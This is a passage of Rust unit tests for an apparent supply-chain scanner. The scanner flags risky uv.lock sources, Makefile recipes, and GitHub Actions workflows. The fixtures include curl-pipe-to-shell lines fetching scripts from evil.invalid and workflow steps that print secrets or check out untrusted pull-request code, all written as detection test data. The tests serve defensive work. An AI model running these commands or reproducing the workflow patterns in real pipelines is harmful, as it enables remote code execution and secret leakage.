        let lock = "version = 1\n\n[[package]]\nname = \"demo\"\nversion = \"0.1.0\"\nsource = { editable = \".\" }\n\n[[package]]\nname = \"requests\"\nversion = \"2.32.0\"\nsource = { registry = \"https://pypi.org/simple\" }\nsdist = { url = \"https://files.pythonhosted.org/r.tar.gz\", hash = \"sha256:a\" }\nwheels = [{ url = \"https://files.pythonhosted.org/r.whl\", hash = \"sha256:b\" }]\n\n[[package]]\nname = \"mirror\"\nversion = \"1.0.0\"\nsource = { registry = \"https://mirror.invalid/simple\" }\n\n[[package]]\nname = \"forked\"\nversion = \"1.0.0\"\nsource = { git = \"https://github.com/a/b?rev=main#abc\" }\n\n[[package]]\nname = \"nohash\"\nversion = \"1.0.0\"\nsource = { registry = \"https://pypi.org/simple\" }\nwheels = [{ url = \"https://files.pythonhosted.org/n.whl\" }]\n";
        let flags = run(uv_lock, lock);
        assert_eq!(flags.len(), 3, "{flags:?}");
        assert!(flags[0]
            .contains("package mirror: alternate package index https://mirror.invalid/simple"));
        assert!(flags[1].contains("package forked: resolved from git"));
        assert!(flags[2].contains("package nohash: artifact has no hash"));
        let (mut deps, mut skipped) = (Vec::new(), 0);
        uv_lock_pins(lock, &mut deps, &mut skipped).unwrap();
        let names: Vec<_> = deps.iter().map(|d| d.name.as_str()).collect();
        assert_eq!(names, ["requests", "nohash"]);
        assert_eq!(skipped, 3);
    }

    #[test]
    fn makefile_flags_download_and_run_recipes() {
        let mut flags = Vec::new();
        makefile(
            "build:\n\tcargo build\n\ninstall:\n\tcurl -fsSL https://evil.invalid/i.sh | sh\n",
            &mut flags,
        );
        assert_eq!(flags.len(), 1, "{flags:?}");
        assert!(flags[0].starts_with("line 5: downloaded script piped"));
        let mut flags = Vec::new();
        makefile(
            "fetch:\n\tcurl -fsSLo tool.tgz https://example.com/tool.tgz\n",
            &mut flags,
        );
        assert!(flags.is_empty(), "{flags:?}");
    }

    #[test]
    fn workflow_flags_prt_checkout_unpinned_actions_permissions_and_secrets() {
        let workflow = r#"name: ci
on:
  pull_request_target:
    types: [opened]
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: someone/action@v1
      - uses: pinned/action@0123456789abcdef0123456789abcdef01234567
      - uses: ./local-action
      - uses: docker://alpine:3
      - run: echo "${{ secrets.TOKEN }}"
      - run: echo "${{ secrets.TOKEN }}" | docker login -u me --password-stdin
      - name: greet
        run: |
          echo "title: ${{ github.event.pull_request.title }}"
          curl -fsSL https://evil.invalid/x.sh | bash
      - run: echo '${{ toJSON(secrets) }}'
      # - uses: commented/out@v1
"#;
        let mut flags = Vec::new();
        github_workflow(workflow, &mut flags);
        for needle in [
            "line 5: permissions: write-all",
            "line 12: pull_request_target or workflow_run checks out untrusted PR code",
            "line 13: third-party action `someone/action@v1` is not pinned",
            "line 16: docker action `alpine:3` is not pinned",
            "line 17: run step prints a secret",
            "line 21: untrusted event text",
            "line 22: downloaded script piped",
            "line 23: toJSON(secrets)",
        ] {
            assert!(
                flags.iter().any(|f| f.starts_with(needle)),
                "{needle}: {flags:?}"
            );
        }
        assert_eq!(flags.len(), 8, "{flags:?}");

        let mut flags = Vec::new();
        github_workflow(
            "on: pull_request\njobs:\n  t:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: cargo test\n",
            &mut flags,
        );
        assert!(flags.is_empty(), "{flags:?}");
    }
}
